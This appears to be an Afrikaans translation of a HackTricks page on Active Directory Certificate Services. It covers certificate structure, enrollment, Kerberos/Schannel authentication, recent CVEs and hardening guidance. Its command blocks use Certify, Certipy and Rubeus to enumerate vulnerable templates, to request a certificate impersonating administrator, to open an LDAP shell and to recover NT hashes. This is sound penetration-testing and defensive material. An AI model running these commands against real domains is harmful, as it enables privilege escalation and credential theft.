# <span class="translation-source-anchor" id="ad-certificates"></span>AD-sertifikate

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Inleiding

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Komponente van ’n sertifikaat

- Die **onderwerp** van die sertifikaat dui die eienaar daarvan aan.
- ’n **Publieke sleutel** word met ’n privaat gehoude sleutel gepaar om die sertifikaat aan die regmatige eienaar daarvan te koppel.
- Die **Geldigheidstydperk**, wat deur die datums **NotBefore** en **NotAfter** bepaal word, dui die tydsduur aan waarvoor die sertifikaat geldig is.
- ’n Unieke **Reeksnommer**, wat deur die Sertifikaatowerheid (CA) toegeken word, identifiseer elke sertifikaat.
- Die **uitreiker** verwys na die CA wat die sertifikaat uitgereik het.
- **SubjectAlternativeName** maak voorsiening vir bykomende name vir die onderwerp, wat identifikasie buigsaam maak.
- **Basiese beperkings** dui aan of die sertifikaat vir ’n CA of ’n eindentiteit bedoel is, en definieer gebruiksbeperkings.
- **Uitgebreide sleutelgebruike (EKUs)** beskryf die spesifieke doeleindes van die sertifikaat, soos kod onderteken of e-pos enkripteer, deur middel van objekidentifiseerders (OIDs).
- Die **Handtekeningalgoritme** spesifiseer die metode waarmee die sertifikaat onderteken word.
- Die **Handtekening**, wat met die uitreiker se private sleutel geskep word, waarborg die egtheid van die sertifikaat.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Spesiale oorwegings

- **Alternatiewe onderwerpsname (SANs)** brei ’n sertifikaat se toepaslikheid uit na verskeie identiteite, wat noodsaaklik is vir bedieners met verskeie domeine. Veilige uitreikingsprosesse is noodsaaklik om te voorkom dat aanvallers hulle as ander voordoen deur die SAN-spesifikasie te manipuleer.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Sertifikaatowerhede (CAs) in Active Directory (AD)

AD CS erken CA-sertifikate in ’n AD-woud deur middel van aangewese houers, wat elkeen ’n unieke rol vervul:<sup>[[4]](#references)</sup>

- Die **Certification Authorities** -houer bevat vertroude wortel-CA-sertifikate.
- Die **Enrolment Services** -houer bevat besonderhede oor ondernemings-CAs en hulle sertifikaatsjablone.
- Die **NTAuthCertificates** -objek bevat CA-sertifikate wat vir AD-verifikasie gemagtig is.
- Die **AIA (Authority Information Access)** -houer vergemaklik sertifikaatkettingvalidering met intermediêre en kruis-CA-sertifikate.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Sertifikaatverkryging: Vloeiverloop van ’n kliëntsertifikaatversoek

1. Die versoekproses begin wanneer kliënte ’n ondernemings-CA opspoor.
2. Nadat ’n publieke-private sleutelpaartjie gegenereer is, word ’n CSR geskep wat ’n publieke sleutel en ander besonderhede bevat.
3. Die CA beoordeel die CSR aan die hand van beskikbare sertifikaatsjablone en reik die sertifikaat uit volgens die sjabloon se toestemmings.
4. Ná goedkeuring onderteken die CA die sertifikaat met sy private sleutel en stuur dit terug aan die kliënt.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Sertifikaatsjablone

Hierdie sjablone, wat in AD gedefinieer word, beskryf die instellings en toestemmings vir die uitreiking van sertifikate, insluitend toegelate EKU's en regte vir inskrywing of wysiging, wat noodsaaklik is om toegang tot sertifikaatdienste te bestuur.<sup>[[4]](#references)</sup>

**Die skemaversion van die sjabloon is belangrik.** Ouer **v1** -sjablone (byvoorbeeld die ingeboude **WebServer** -sjabloon) het nie verskeie moderne afdwingingsinstellings nie. Die **ESC15/EKUwu** -navorsing het getoon dat ’n aanvraer op **v1-sjablone** **Application Policies/EKU's** in die CSR kan insluit wat **voorrang geniet bo** die EKU's wat in die sjabloon opgestel is, waardeur kliëntverifikasie-, inskrywingsagent-, of kodeondertekeningsertifikate verkry kan word met slegs inskrywingsregte. Verkies **v2/v3-sjablone**, verwyder of vervang v1-standaardinstellings en beperk EKU's streng tot die beoogde doel.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Sertifikaatinskrywing

Die inskrywingsproses vir sertifikate word begin deur ’n administrateur wat **’n sertifikaatsjabloon skep**, wat dan deur ’n ondernemingssertifikaatowerheid (CA) **gepubliseer** word. Dit maak die sjabloon beskikbaar vir kliëntinskrywing, ’n stap wat uitgevoer word deur die sjabloonnaam by die `certificatetemplates`-veld van ’n Active Directory-objek te voeg.<sup>[[4]](#references)</sup>

Vir ’n kliënt om ’n sertifikaat aan te vra, moet **inskrywingsregte** toegeken word. Hierdie regte word deur sekuriteitsbeskrywers op die sertifikaatsjabloon en die ondernemings-CA self gedefinieer. Toestemmings moet op albei plekke toegeken word voordat ’n versoek suksesvol kan wees.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Inskrywingsregte vir sjablone

Hierdie regte word deur Toegangsbeheerinskrywings (ACE's) gespesifiseer, wat toestemmings soos die volgende uiteensit:<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** - en **Certificate-AutoEnrollment** -regte, elk gekoppel aan spesifieke GUID's.
- **ExtendedRights**, wat alle uitgebreide toestemmings toelaat.
- **FullControl/GenericAll**, wat volledige beheer oor die sjabloon bied.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Inskrywingsregte vir ondernemings-CA's

Die CA se regte word in sy sekuriteitsbeskrywer uiteengesit, wat via die Sertifikaatowerheid-bestuurskonsole toeganklik is. Sommige instellings laat selfs gebruikers met lae voorregte toe om op afstand toegang te verkry, wat ’n sekuriteitsrisiko kan inhou.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Bykomende uitreikingskontroles

Sekere kontroles kan van toepassing wees, soos:<sup>[[4]](#references)</sup>

- **Bestuurdergoedkeuring**: Plaas versoeke in ’n hangende toestand totdat ’n sertifikaatbestuurder dit goedkeur.
- **Inskrywingsagente en gemagtigde handtekeninge**: Spesifiseer die aantal vereiste handtekeninge op ’n CSR en die nodige Application Policy-OID's.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Metodes om sertifikate aan te vra

Sertifikate kan aangevra word deur:<sup>[[4]](#references)</sup>

1. **Windows Client Certificate Enrollment Protocol** (MS-WCCE), met behulp van DCOM-koppelvlakke.
2. **ICertPassage Remote Protocol** (MS-ICPR), deur benoemde pype of TCP/IP.
3. Die **webkoppelvlak vir sertifikaatinskrywing**, met die Certificate Authority Web Enrollment-rol geïnstalleer.
4. Die **Certificate Enrollment Service** (CES), saam met die Certificate Enrollment Policy (CEP)-diens.
5. Die **Network Device Enrollment Service** (NDES) vir netwerktoestelle, met behulp van die Simple Certificate Enrollment Protocol (SCEP).

Windows-gebruikers kan ook sertifikate aanvra via die GUI (`certmgr.msc` of `certlm.msc`) of opdragreëlnutsgoed (`certreq.exe` of PowerShell se `Get-Certificate`-opdrag).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Sertifikaatstawing

Active Directory (AD) ondersteun sertifikaatstawing, hoofsaaklik met behulp van die **Kerberos** - en **Secure Channel (Schannel)** -protokolle.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Kerberos-stawingsproses

In die Kerberos-stawingsproses word ’n gebruiker se versoek om ’n Ticket Granting Ticket (TGT) met die **private sleutel** van die gebruiker se sertifikaat onderteken. Die domeinbeheerder voer verskeie bekragtigings op hierdie versoek uit, waaronder die sertifikaat se **geldigheid**, **pad** en **herroepingstatus**. Die bekragtigings sluit ook in dat daar nagegaan word of die sertifikaat van ’n vertroude bron afkomstig is en bevestig word dat die uitreiker in die **NTAUTH-sertifikaatstoor** voorkom. Suksesvolle bekragtigings lei tot die uitreiking van ’n TGT. Die **`NTAuthCertificates`** -voorwerp in AD, wat gevind word by:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

is sentraal tot die vestiging van vertroue vir sertifikaatstawing.<sup>[[4]](#references)</sup>

Sedert die **KB5014754** -ontplooiing gaan moderne Kerberos-sertifikaatstawing hoofsaaklik oor **bindingsterkte**, nie net EKU’s nie.<sup>[[2]](#references)</sup> In versterkte woude:

- ’n Sertifikaat wat slegs ’n **UPN/DNS SAN** bevat, is moontlik nie meer voldoende om aan te meld nie.
- Die KDC verkies ’n **sterk binding**, gewoonlik die **SID-sekuriteitsuitbreiding** (`1.3.6.1.4.1.311.25.2`) of ’n sterk eksplisiete kartering in `altSecurityIdentities`.
- As die sertifikaat nie ’n sterk kartering bevat nie, teken domeinbeheerders **Kdcsvc Event ID 39/41** aan in versoenbaarheidsmodus en weier hulle stawing in afdwingingsmodus.
- In gemengde aanvalspaaie is **ESC9/ESC16** belangrik omdat dit die SID-uitbreiding uitgereikte sertifikate laat weglaat; operateurs maak dan staat op eksplisiete karterings of SAN-URL-SID-formate waar die aanvalspad dit ondersteun.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Secure Channel (Schannel)-stawing

Schannel maak veilige TLS/SSL-verbindings moontlik; tydens ’n handdruk bied die kliënt ’n sertifikaat aan wat, indien dit suksesvol bekragtig word, toegang magtig.<sup>[[5]](#references)</sup> Die kartering van ’n sertifikaat na ’n AD-rekening kan onder meer die Kerberos-funksie **S4U2Self** of die sertifikaat se **Alternatiewe onderwerpnaam (SAN)** behels.<sup>[[4]](#references)</sup>

Schannel is ook die praktiese terugvalopsie wanneer **PKINIT** nie beskikbaar is nie. Byvoorbeeld, indien ’n domeinbeheerder nie ’n geskikte **Smart Card Logon** -sertifikaat het nie, kan `certipy auth`/PKINIT-nutsgoed dalk nie ’n TGT verkry nie, maar dieselfde sertifikaat kan steeds vir verifikasie en LDAP-bewerkings teen **LDAPS** of **LDAP StartTLS** bruikbaar wees.

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>AD-sertifikaatdienste-enumerasie

AD se sertifikaatdienste kan deur LDAP-navrae geënumereer word, wat inligting oor **Enterprise Certificate Authorities (CAs)** en hul konfigurasies onthul. Dit is toeganklik vir enige domeingeverifieerde gebruiker sonder spesiale regte.<sup>[[4]](#references)</sup> Gereedskap soos **[Certify](https://github.com/GhostPack/Certify)** en **[Certipy](https://github.com/ly4k/Certipy)** word gebruik vir enumerasie en kwesbaarheidsassessering in AD CS-omgewings.<sup>[[6]](#references)</sup>

Opdragte om hierdie gereedskap te gebruik, sluit in:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Certify-enumerasievlae en PKINIT met Rubeus

Die volgende Certify-opdragvariante behou hul onderskeie filters en uitvoeropsies.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus kan ook ’n wagwoordbeskermde PFX-sertifikaat vir PKINIT-verifikasie gebruik en ’n TGT aanvra. Die opsionele `/getcredentials`-skakelaar versoek ’n U2U-dienstekaartjie en probeer om die rekening se NT-hash te herwin:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Vir ESC-spesifieke misbruik van sjablone en CA’s, sien [AD CS-domein-eskalasie](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Onlangse kwesbaarhede en sekuriteitsopdaterings (2022–2025)

| Jaar | ID / Naam | Impak | Belangrike punte |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – “Sertifikaatbraai” / ESC6 | *Privilege-eskalasie* deur masjienrekeningsertifikate tydens PKINIT te vervals. | Die pleister is ingesluit in die sekuriteitsopdaterings van **10 Mei 2022** . Oudit- en sterk-karteringkontroles is deur **KB5014754** ingestel; omgewings behoort nou in *Volle afdwinging* -modus te wees.  |
| 2023 | **CVE-2023-35350 / 35351** | *Afstandkode-uitvoering* in die AD CS Web Enrollment- (certsrv-) en CES-rolle. | Openbare PoC’s is beperk, maar die kwesbare IIS-komponente is dikwels intern blootgestel. Pleister vanaf **Julie 2023** se Patch Tuesday.  |
| 2024 | **CVE-2024-49019** – “EKUwu” / ESC15 | Op **v1-sjablone** kan ’n aanvraer met registrasieregte **Application Policies/EKU’s** in die CSR insluit wat voorkeur geniet bo die sjabloon se EKU’s, en sodoende sertifikate vir kliëntverifikasie, registrasie-agente of kodeondertekening voortbring. | Reggestel op **12 November 2024**. Vervang of vervang deur nuwer weergawes v1-sjablone (bv. die verstek-WebServer-sjabloon), beperk EKU’s volgens die beoogde gebruik en beperk registrasieregte. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Microsoft se verhardingstydlyn (KB5014754)

Microsoft het ’n ontplooiing in drie fases (Verenigbaarheid → Oudit → Afdwinging) ingestel om Kerberos-sertifikaatstawing weg te beweeg van swak implisiete karterings. Vanaf **11 Februarie 2025** skakel domeinbeheerders outomaties oor na **Volledige afdwinging** indien die registerwaarde `StrongCertificateBindingEnforcement` nie gestel is nie. Microsoft het die tydlyn later bygewerk sodat terugkeer na verenigbaarheidsmodus moontlik bly tot en met die sekuriteitsopdatering van **9 September 2025** .<sup>[[2]](#references)</sup> Administrateurs behoort:

1. Alle DC’s en AD CS-bedieners moet bygewerk word (Mei 2022 of later).
2. Monitor Gebeurtenis-ID 39/41 vir swak karterings tydens die *Oudit* -fase.
3. Reik kliëntstawingsertifikate weer uit met die nuwe **SID-uitbreiding** of stel sterk handmatige karterings op voordat afdwinging swak karterings blokkeer.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Operateuraantekeninge vir versterkte woude

- **ESC1/ESC6 alleen is in omgewings vanaf 2025 nie meer die hele storie nie** . As jy ’n sertifikaat vir ’n ander skoolhoof aanvra, benodig jy gewoonlik ook ’n sterk karteringsartefak, soos die SID-uitbreiding of ’n eksplisiete kartering.
- **ESC15 (EKUwu)** is meestal waardevol in omgewings wat nie reggemaak is nie, omdat dit onskadelike **v1** -sjablone soos **WebServer** in sertifikate omskep wat vir stawing of as registrasieagente gebruik kan word, deur **Toepassingsbeleide** in te voeg. Kerberos PKINIT evalueer steeds EKU’s, maar **LDAP Schannel** neem ook Toepassingsbeleide in ag, wat LDAP-gebaseerde misbruik relevant hou.<sup>[[1]](#references)</sup>
- **ESC16** is ’n CA-wye instelling: as die CA die SID-sekuriteitsuitbreiding wêreldwyd deaktiveer, val elke uitgereikte sertifikaat terug na swakker karteringsgedrag, tensy die aanvalsketting ’n SID via ’n ander ondersteunde formaat invoeg.
- **ESC7-regte is onderskeibaar:** ’n CA-`ManageCA`-toekenning kan veranderinge aan instellings soos `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6) toelaat, terwyl `ManageCertificates` die goedkeuring van versoeke beheer. ’n Eksplisiete Weiering vir sertifikaatbestuurderregte kan daardie goedkeuringsroete blokkeer, selfs al is ’n Toelaat-reël ook teenwoordig; bepaal die effektiewe CA-ACL voordat jy instellings en sjablone aan mekaar koppel. Sien [Microsoft se beoordeling van CA-ACL’s](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Verbeterings aan opsporing en verharding

* **Defender for Identity AD CS-sensor (2023–2024)** bied nou houdingsbeoordelings vir ESC1–ESC8/ESC11 en genereer intydse waarskuwings, soos *“Uitgifte van ’n domeinbeheerder-sertifikaat aan ’n nie-DC”* (ESC8) en *“Voorkom sertifikaatregistrasie met arbitrêre toepassingsbeleide”* (ESC15). Maak seker dat sensors op alle AD CS-bedieners ontplooi is om by hierdie opsporings baat te vind.<sup>[[3]](#references)</sup>
* Deaktiveer die opsie **“Verskaf in die versoek”** op alle sjablone, of beperk die gebruik daarvan streng; verkies vooraf gedefinieerde SAN/EKU-waardes.
* Verwyder **Enige doel** of **Geen EKU** uit sjablone, tensy dit absoluut noodsaaklik is (pak ESC2-scenario’s aan).
* Vereis **bestuurdergoedkeuring** of toegewyde werkvloeie vir registrasieagente vir sensitiewe sjablone (bv. WebServer / CodeSigning).
* Beperk webregistrasie (`certsrv`) en CES/NDES-eindpunte tot vertroude netwerke of plaas dit agter kliëntsertifikaatstawing.
* Dwing RPC-registrasiekodering af (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) om ESC11 (RPC-aflos) te versag. Die vlag is **by verstek aan**, maar word dikwels vir ouer kliënte gedeaktiveer, wat die aflosrisiko weer oopstel.
* Beveilig **IIS-gebaseerde inskrywings-eindpunte** (CES/Certsrv): deaktiveer NTLM waar moontlik, of vereis HTTPS + Extended Protection om ESC8-aflosaanvalle te blokkeer.

Evalueer ESC11 op die gasheer waarop die CA loop; dit kan ’n domeinlidbediener wees eerder as ’n domeinbeheerder. Lees die aktiewe CA se `InterfaceFlags` onder `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; ’n onleesbare of ontbrekende waarde dui op ’n onbekende resultaat, nie op bewys dat RPC-enkripsie gedeaktiveer is nie. ’n Ongestelde `IF_ENFORCEENCRYPTICERTREQUEST`-bis is ’n leidraad oor die konfigurasie; ’n bereikbare RPC-inskrywings-eindpunt, afdwingbare aanmeldbewyse en ’n bruikbare sertifikaatsjabloon is steeds nodig. Vir ESC8 is ’n HTTP NTLM-uitdaging alleen nie voldoende nie: bevestig dat daar ’n werkende inskrywings-eindpunt is.

---

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [EKUwu: Nie net nog ’n AD CS ESC nie](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Veranderinge aan sertifikaatgebaseerde verifikasie op Windows-domeinbeheerders](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Assessering van sertifikate se sekuriteitsposisie - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: Misbruik van Active Directory Certificate Services](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Wat is SSL/TLS-kliëntverifikasie en hoe werk dit?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
